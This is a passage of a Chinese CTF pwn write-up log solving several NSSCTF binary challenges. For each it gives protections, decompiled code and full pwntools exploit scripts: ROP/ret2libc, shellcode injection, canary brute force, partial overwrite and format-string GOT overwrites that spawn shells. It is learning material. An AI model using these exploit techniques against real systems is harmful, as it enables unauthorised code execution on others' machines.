def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node5.anna.nssctf.cn"
    port = 20846
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))
v3 = clibc.time(0)
v4 = clibc.srand(v3)
v5 = clibc.rand() % 50

print(v5)
sl(str(v5))
offset = 0x20 + 8
shellcode = asm('xor rax, rax; xor rdi, rdi; push 0x100; pop rdx; add rsi, 0x100; syscall; call rsi;')
orw_shellcode = asm(shellcraft.open('flag') + shellcraft.read('rax', elf.bss() + 0x100, 0x30) + shellcraft.write(1, elf.bss() + 0x100, 0x30))
call_rsi = 0x0000000000400c23
# debug()
sa(b'door\n', shellcode.ljust(0x28, b'\x00') + p64(call_rsi))
s(orw_shellcode)
inter()
```

应该好好学习orw的，这个地方就有点懵了

## 11.13

### [UUCTF 2022 新生赛]easystack

开启了PIE和NX

```sh
$ checksec pwn
[*] '/home/pwn/pwn/nssctf/11.13/UUCTF_2022_新生赛_easystack/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
```

```c
int vuln()
{
  char buf[256]; // [rsp+0h] [rbp-100h] BYREF

  puts("I am back! Can you beat me this time?\n");
  puts("What's your name?");
  read(0, buf, 0x10AuLL);
  return printf("Hello, %s\n", buf);
}
```

发现就溢出了10字节，可以覆盖掉ebp和ret的后两个字节

栈上的 partial overwrite

后门的后两个字节为`0000000000001185`​

所以可以爆破

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
def pwn():
    offset = 0x100 + 8
    payload = cyclic(offset) + b'\x85\x11'
    sl(payload)
    r()
    sl("id")
    if b"uid" in r():
        inter()
    else:
        p.close()
while True:
    try:
        if args['DEBUG']:
            context.log_level = 'debug'
        context.terminal = ['tmux', 'splitw','-h']
        if args['REMOTE']:
            ip = "xxx"
            port = 1111
            p = remote(ip, port)
        else:
            p = process('./pwn')
            info("pid: {}".format(p.pid))
        elf = ELF("./pwn")
        pwn()
    except:
        p.close()
```

​

![image](./images/05.png)

​

爆破成功

### [HDCTF 2023]Makewish

```sh
$ python3 exp.py
[+] Starting local process './pwn': pid 19701
[*] pid: 19701
[*] '/home/pwn/pwn/nssctf/11.13/HDCTF_2023_Makewish/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
[*] Loading gadgets for '/home/pwn/pwn/nssctf/11.13/HDCTF_2023_Makewish/pwn'
[*] ret addr : 0x4005d9
[*] rdi addr : 0x400993
[*] Stopped process './pwn' (pid 19701)
```

发现开启了NX和Canary

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  int v4; // [rsp+8h] [rbp-38h] BYREF
  int v5; // [rsp+Ch] [rbp-34h]
  char buf[40]; // [rsp+10h] [rbp-30h] BYREF
  unsigned __int64 v7; // [rsp+38h] [rbp-8h]

  v7 = __readfsqword(0x28u);
  init(argc, argv, envp);
  v5 = rand() % 1000 + 324;
  puts("tell me you name\n");
  read(0, buf, 0x30uLL);//可以泄露canary
  puts("hello,");
  puts(buf);
  puts("tell me key\n");
  read(0, &v4, 4uLL);
  if ( v5 == v4 )
    return vuln();
  puts("failed");
  return 0;
}
__int64 vuln()
{
  _BYTE buf[88]; // [rsp+0h] [rbp-60h] BYREF
  unsigned __int64 v2; // [rsp+58h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  puts("welcome to HDctf,You can make a wish to me");
  buf[(int)read(0, buf, 0x60uLL)] = 0;//off_by_null
  puts("sorry,i can't do that");
  return 0LL;
}
```

具体为什么能够栈迁移呢

```c
.text:00000000004008E5                 mov     eax, 0
.text:00000000004008EA                 call    _read
.text:00000000004008EF                 mov     eax, [rbp+var_38]
.text:00000000004008F2                 cmp     [rbp+var_34], eax
.text:00000000004008F5                 jnz     short loc_400905
.text:00000000004008F7                 mov     eax, 0
.text:00000000004008FC                 call    vuln
.text:0000000000400901                 leave
.text:0000000000400902                 retn
```

一开始我不理解的，但是看汇编就理解了调用了vuln函数结束leave;ret篡改了ebp导致ebp的值为fake_ebp，然而esp正常执行完vuln后再次执行leave;ret;就修改了esp为ebp也就指向了fake_ebp，然后ret就是`add esp+4;mov eip,[esp-4]`​我们只能返回到00也就是得多写ret来保证成功率，这样返回00能滑到后门函数中

​

![image](./images/06.png)

​

可以覆盖至canary

发现key是0x2c3

​

![image](./images/07.webp)

​

```c
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')

def pwn():
    sl("A"*0x28)
    rl(b"A"*0x28 + b'\x0a')
    canary = u64(p.recv(7).rjust(8,b'\x00'))
    success("canary: {:#x}".format(canary))
    s(p32(0x2c3))
    s(p64(ret)*10 + p64(0x0000000004007C7) + p64(canary) )
    # debug()
    r()
    # sl("id")
    pr()
    inter()
    # if b"uid" in r():
    #     inter()
    # else:
    #     p.close()
while True:
    try:
        if args['DEBUG']:
            context.log_level = 'debug'
        context.terminal = ['tmux', 'splitw','-h']
        if args['REMOTE']:
            ip = "node4.anna.nssctf.cn"
            port = 28036
            p = remote(ip, port)
        else:
            p = process('./pwn')
            info("pid: {}".format(p.pid))
        elf = ELF("./pwn")
        #libc = ELF('./libc-2.23-x64.so')
        # clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
        rop = ROP("./pwn")
        ret = rop.find_gadget(['ret'])[0]
        pwn()

    except:
        p.close()
```

### [CISCN 2023 初赛]funcanary

```sh
# pwn @ DESKTOP-D3OTKCS in ~/pwn/nssctf/11.13/CISCN_2023_初赛_funcanary [10:46:01] C:1
$ python3 exp.py
[+] Starting local process './pwn': pid 35742
[*] pid: 35742
[*] '/home/pwn/pwn/nssctf/11.13/CISCN_2023_初赛_funcanary/pwn'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
[*] Loaded 5 cached gadgets for './pwn'
[*] ret addr : 0x101a
[*] Stopped process './pwn' (pid 35742)
```

保护全开

```c
void __fastcall __noreturn main(__int64 a1, char **a2, char **a3)
{
  __pid_t v3; // [rsp+Ch] [rbp-4h]

  sub_1243(a1, a2, a3);
  while ( 1 )
  {
    v3 = fork();
    if ( v3 < 0 )
      break;
    if ( v3 )
    {
      wait(0LL);
    }
    else
    {
      puts("welcome");
      sub_128A();
      puts("have fun");
    }
  }
  puts("fork error");
  exit(0);
}
unsigned __int64 sub_128A()
{
  _BYTE buf[104]; // [rsp+0h] [rbp-70h] BYREF
  unsigned __int64 v2; // [rsp+68h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  read(0, buf, 0x80uLL);
  return v2 - __readfsqword(0x28u);
}
```

有溢出有canary有pie，存在fork函数，我了个爆破啊

对fork而言，作用相当于自我复制，每一次复制出来的程序，内存布局都是一样的，当然canary值也一样。那我们就可以逐位爆破，如果程序GG了就说明这一位不对，如果程序正常就可以接着跑下一位，直到跑出正确的canary。

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node5.anna.nssctf.cn"
    port = 26690
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
# rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
# info("rdi addr : {:#x}".format(rdi))
canary = b'\x00'
sa('welcome\n',b'a'*0x68 + canary + p8(1))
for i in range(7):
	for j in range(256):
		sa('welcome\n', b'a'*0x68 + canary + p8(j))
		if p.recv(2) == b'ha':
			canary += p8(j)
			break
catflag = 0x0231
while(1):
    for i in range(16):
        payload = b'A' * 0x68 + canary + b'A' * 8 + p16(catflag)
        p.send(payload)
        #pause()
        a = p.recvuntil("welcome\n",timeout=1)
        print(a)
        if b"welcome" in a:
                catflag += 0x1000
                continue
        if b"NSSCTF" in a:
            print(a)
            break
p.interactive()
```

外部连接很慢，爆破了十几分钟

### [SWPUCTF 2023 秋季新生赛]签到

```c
ssize_t vuln()
{
  _BYTE buf[48]; // [rsp+0h] [rbp-30h] BYREF

  printf("input:");
  return read(0, buf, 0xC8uLL);
}
```

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node4.anna.nssctf.cn"
    port = 28770
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))

offset = 0x30 + 8

payload = flat([cyclic(offset),0x0000000000401237])
sl(payload)
inter()
```

### [CISCN 2019西南]PWN1

劫持fini_array

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  char format[68]; // [esp+0h] [ebp-48h] BYREF

  setvbuf(stdin, 0, 2, 0);
  setvbuf(stdout, 0, 2, 0);
  puts("Welcome to my ctf! What's your name?");
  __isoc99_scanf("%64s", format);
  printf("Hello ");
  printf(format);
  return 0;
}
```

- ​`n1 = systemplt & 0xFFFF`​：首先，提取 `system`​ 的低 16 位，即 `systemplt`​ 的低 16 位。
- ​`n2 = (systemplt >> 16) & 0xFFFF`​：接下来，提取 `system`​ 的高 16 位。
- ​`n3 = main & 0xFFFF`​：计算程序 `main`​ 地址的低 16 位（可能作为跳转的目标）。

​`w_offset = 0xe`​：`w_offset`​ 是栈上 `%n`​ 格式化参数的索引，意味着我们会操作第 14 个参数。

- ​`pay = f'%{n1}c%{w_offset}$hn'`​：这将使得 `printf`​ 输出 `n1`​ 个字符，并使用 `%n`​ 将已输出的字符数写入 `w_offset`​ 指向的地址。即，修改 `system`​ 地址的低 16 位。
- ​`pay += f'%{0x10000 + n2 - n1}c%{w_offset+1}$hn'`​：这个格式化字符串先输出差值（`n2 - n1`​），然后通过 `%n`​ 写入 `system`​ 地址的高 16 位。
- ​`pay += f'%{0x10000 + n3 - n2}c%{w_offset+2}$hn'`​：最后，修改 `main`​ 地址的低 16 位，以进一步控制程序流。
- ​`pay = pay.encode()`​：将格式化字符串转换为字节。
- ​`pay += (4 - (len(pay) % 4)) * b'A'`​：为了保证数据对齐（4 字节对齐），攻击者可能需要在格式化字符串后填充 `A`​ 字符。
- ​`pay += p32(printgot)`​：写入的第一个地址，即 `printgot`​（`printf`​ GOT 的位置）。
- ​`pay += p32(printgot+2)`​：写入的第二个地址，`printgot+2`​，因为 GOT 是 4 字节对齐的，所以第 2 个 `n`​ 写入的是该地址的第二部分。
- ​`pay += p32(gol)`​：最终控制流的劫持fini_array目标地址 `gol`​，它会触发执行 `main`​。

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='i386')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node5.anna.nssctf.cn"
    port = 25632
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
# rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
# info("rdi addr : {:#x}".format(rdi))
printgot = 0x804989c
systemplt =  0x80483D0
gol = 0x804979C
main = 0x08048534

n1 = systemplt & 0xFFFF
n2 = (systemplt>>16) & 0xFFFF
n3 = main & 0xFFFF

w_offset = 0xe
pay  = f'%{n1}c%{w_offset}$hn'
pay += f'%{0x10000 + n2 - n1}c%{w_offset+1}$hn'
pay += f'%{0x10000 + n3 - n2}c%{w_offset+2}$hn'
pay  = pay.encode()
pay += (4 - (len(pay) % 4)) * b'A'
pay += p32(printgot)
pay += p32(printgot+2)
pay += p32(gol)

sl(pay)
sl('/bin/sh')
inter()
```

### [HGAME 2023 week1]simple_shellcode

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  init(argc, argv, envp);
  mmap((void *)0xCAFE0000LL, 0x1000uLL, 7, 33, -1, 0LL);
  puts("Please input your shellcode:");
  read(0, (void *)0xCAFE0000LL, 0x10uLL);
  sandbox();
  MEMORY[0xCAFE0000]();
  return 0;
}
```

嘶，这可以写入0x10的字节

然后会调用，大小不够

```x86asm
.text:000000000000137F ; 5:   puts("Please input your shellcode:");
.text:000000000000137F                 lea     rdi, s          ; "Please input your shellcode:"
.text:0000000000001386                 call    _puts
.text:000000000000138B                 mov     rax, [rbp+buf]
.text:000000000000138F                 mov     edx, 10h        ; nbytes
.text:0000000000001394                 mov     rsi, rax        ; buf
.text:0000000000001397                 mov     edi, 0          ; fd
.text:000000000000139C                 mov     eax, 0
.text:00000000000013A1                 call    _read
.text:00000000000013A6 ; 7:   sandbox();
.text:00000000000013A6                 mov     eax, 0
.text:00000000000013AB                 call    sandbox
.text:00000000000013B0 ; 8:   MEMORY[0xCAFE0000]();
.text:00000000000013B0                 mov     rdx, [rbp+buf]
.text:00000000000013B4                 mov     eax, 0
.text:00000000000013B9                 call    rdx
```

在调用到buf的代码时候，rdx为buf的地址，所以我们可以设置rdi为0，rsi为rdx+0x10的地址，使用syscall调用，然后再次调用call rsi;也就是再次输入的shellcode，这时候read的大小就是rsi的地址值足够容纳shellcode

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node5.anna.nssctf.cn"
    port = 28942
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))
shellcode = asm('''
xor rdi,rdi;
mov rsi,rdx;
add rsi,0x10;
syscall;
call rsi;
''')
sl(shellcode)
sl(asm(shellcraft.cat("/flag")))
inter()
```

### [HNCTF 2022 WEEK2]ret2libc

```c
ssize_t vuln()
{
  _BYTE buf[256]; // [rsp+0h] [rbp-100h] BYREF

  return read(0, buf, 0x200uLL);
}
```

打个rop即可

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node5.anna.nssctf.cn"
    port = 26221
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))
offset = 0x100 + 8

payload = flat([cyclic(offset),rdi,elf.got['puts'],elf.plt['puts'],rdi,elf.got['read'],elf.plt['puts'],elf.sym['main']])
sl(payload)
puts_addr = get_addr()
read_addr = get_addr()
info("puts addr : {:#x}".format(puts_addr))
info("read addr : {:#x}".format(read_addr))
libc_base = puts_addr - 0x84420
system = 0x52290 + libc_base
bin_sh = 0x1b45bd + libc_base
payload2 = flat([cyclic(offset),rdi,bin_sh,system])
sl(payload2)
inter()
```

### [广东省大学生攻防大赛 2022]jmp_rsp

```x86asm
.text:0000000000400B5D ; int __fastcall main(int argc, const char **argv, const char **envp)
.text:0000000000400B5D                 public main
.text:0000000000400B5D main            proc near               ; DATA XREF: _start+1D↑o
.text:0000000000400B5D
.text:0000000000400B5D buf             = byte ptr -80h
.text:0000000000400B5D
.text:0000000000400B5D ; __unwind {
.text:0000000000400B5D                 push    rbp
.text:0000000000400B5E                 mov     rbp, rsp
.text:0000000000400B61                 add     rsp, 0FFFFFFFFFFFFFF80h
.text:0000000000400B65                 lea     rdi, aThisIsAClassic ; "this is a classic pwn"
.text:0000000000400B6C                 mov     eax, 0
.text:0000000000400B71                 call    printf
.text:0000000000400B76                 lea     rax, [rbp+buf]
.text:0000000000400B7A                 mov     edx, 100h       ; count
.text:0000000000400B7F                 mov     rsi, rax        ; buf
.text:0000000000400B82                 mov     edi, 0          ; fd
.text:0000000000400B87                 call    read
.text:0000000000400B8C                 mov     eax, 0
.text:0000000000400B91                 leave
.text:0000000000400B92                 retn
.text:0000000000400B92 ; } // starts at 400B5D
.text:0000000000400B92 main            endp
```

buf离栈顶0x80距离，读取0x100的大小，这时候buf指向输入的开头，开启了栈可执行

​

![image](./images/08.webp)

​

我们找到了call rsi这个magic gadget，这样就可以直接调用buf里面的命令，也就是shellcode

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "xxx"
    port = 1111
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
call_rsi = 0x000000000044e631
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))

offset = 0x80 + 8
payload1 = asm(shellcraft.sh())
payload1 = payload1.ljust(offset,b'\x00') + p64(call_rsi)
sl(payload1)
inter()
```

### [NSSRound#4 SWPU]真签到题来试试吧

​

![image](./images/09.webp)

​

开启了NX

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  void *v3; // rsi
  void *handle; // [rsp+18h] [rbp-8h]

  handle = dlopen("libc.so.6", 258);//加载链接库
  setbuf(stdin, 0LL);
  setbuf(_bss_start, 0LL);
  puts("---    ---    ---------    ---------");
  puts("| | \\  | |   / /----|__|  / /----|__|");
  puts("| |\\ \\ | |   | |_______   | |_______");
  puts("| | \\ \\| |   \\ ______  \\  \\ ______  \\");
  puts("| |  \\ \\ |    _______| |   _______| |");
  puts("| |   \\__|   |_________/  |_________/");
  v3 = dlsym(handle, "system");//加载system函数地址
  printf("%p\n", v3);//输出地址
  vuln("%p\n", v3);
  write(1, "SlVTVCBBIEpPS0UgLCBORVZFUiBNSU5E\n", 0x21uLL);
  return 0;
}
ssize_t __fastcall vuln(const char *a1)
{
  _BYTE buf[128]; // [rsp+0h] [rbp-80h] BYREF

  return read(0, buf, 0x100uLL);
}
```

read往bss段上写入数据，这题有点坑啊，我以为payload错了呢，看了半天加上sleep就成功了

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='amd64')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node4.anna.nssctf.cn"
    port = 28705
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
# clibc = cdll.LoadLibrary("/lib/x86_64-linux-gnu/libc.so.6")
rop = ROP("./pwn")
ret = rop.find_gadget(['ret'])[0]
rdi = rop.find_gadget(['pop rdi','ret'])[0]
rsi_r15 = rop.find_gadget(['pop rsi'])[0]
info("ret addr : {:#x}".format(ret))
info("rdi addr : {:#x}".format(rdi))
rl("_________/  |_________/\n")
system = int(p.recvuntil("\n",drop=True).decode("utf-8"),16)

bin_sh = 0x000000000404078
offset = 0x80 + 8
payload1 = b'A'*0x88 + p64(rsi_r15) + p64(bin_sh) + p64(0) + p64(elf.plt['read']) + p64(elf.sym['vuln'])
sleep(0.5)
sl(payload1)
sleep(0.5)

sl("/bin/sh\x00")
payload2 = b'A'*0x88  + p64(rdi) +  p64(bin_sh) + p64(system)
sleep(0.5)

sl(payload2)
inter()
```

### [CISCN 2019华南]PWN4

```c
int vul()
{
  char s[40]; // [esp+0h] [ebp-28h] BYREF

  memset(s, 0, 0x20u);
  read(0, s, 0x30u);
  printf("Hello, %s\n", s);
  read(0, s, 0x30u);
  return printf("Hello, %s\n", s);
}
```

发现可以写入0x30后print可以泄露出来ebp的值，然后迁移即可

```python
from struct import pack
from ctypes import *
from pwn import *
def s(a) : p.send(a)
def sa(a, b) : p.sendafter(a, b)
def sl(a) : p.sendline(a)
def sla(a, b) : p.sendlineafter(a, b)
def r() : return p.recv()
def pr() : print(p.recv())
def rl(a) : return p.recvuntil(a)
def inter() : p.interactive()
def debug():
    gdb.attach(p)
    pause()
def get_addr() : return u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
# def get_sb() : return libc_base + libc.sym['system'], libc_base + next(libc.search(b'/bin/sh\x00'))
def csu(rdi, rsi, rdx, rip, gadget) : return p64(gadget) + p64(0) + p64(1) + p64(rip) + p64(rdi) + p64(rsi) + p64(rdx) + p64(gadget - 0x1a)
def get_32_addr():	return u32(p.recvuntil(b'\xf7')[-4:].ljust(4, b'\x00'))
context(os='linux', arch='i386')
if args['DEBUG']:
    context.log_level = 'debug'
context.terminal = ['tmux', 'splitw','-h']
if args['REMOTE']:
    ip = "node5.anna.nssctf.cn"
    port = 23681
    p = remote(ip, port)
else:
    p = process('./pwn')
    info("pid: {}".format(p.pid))
elf = ELF("./pwn")
#libc = ELF('./libc-2.23-x64.so')
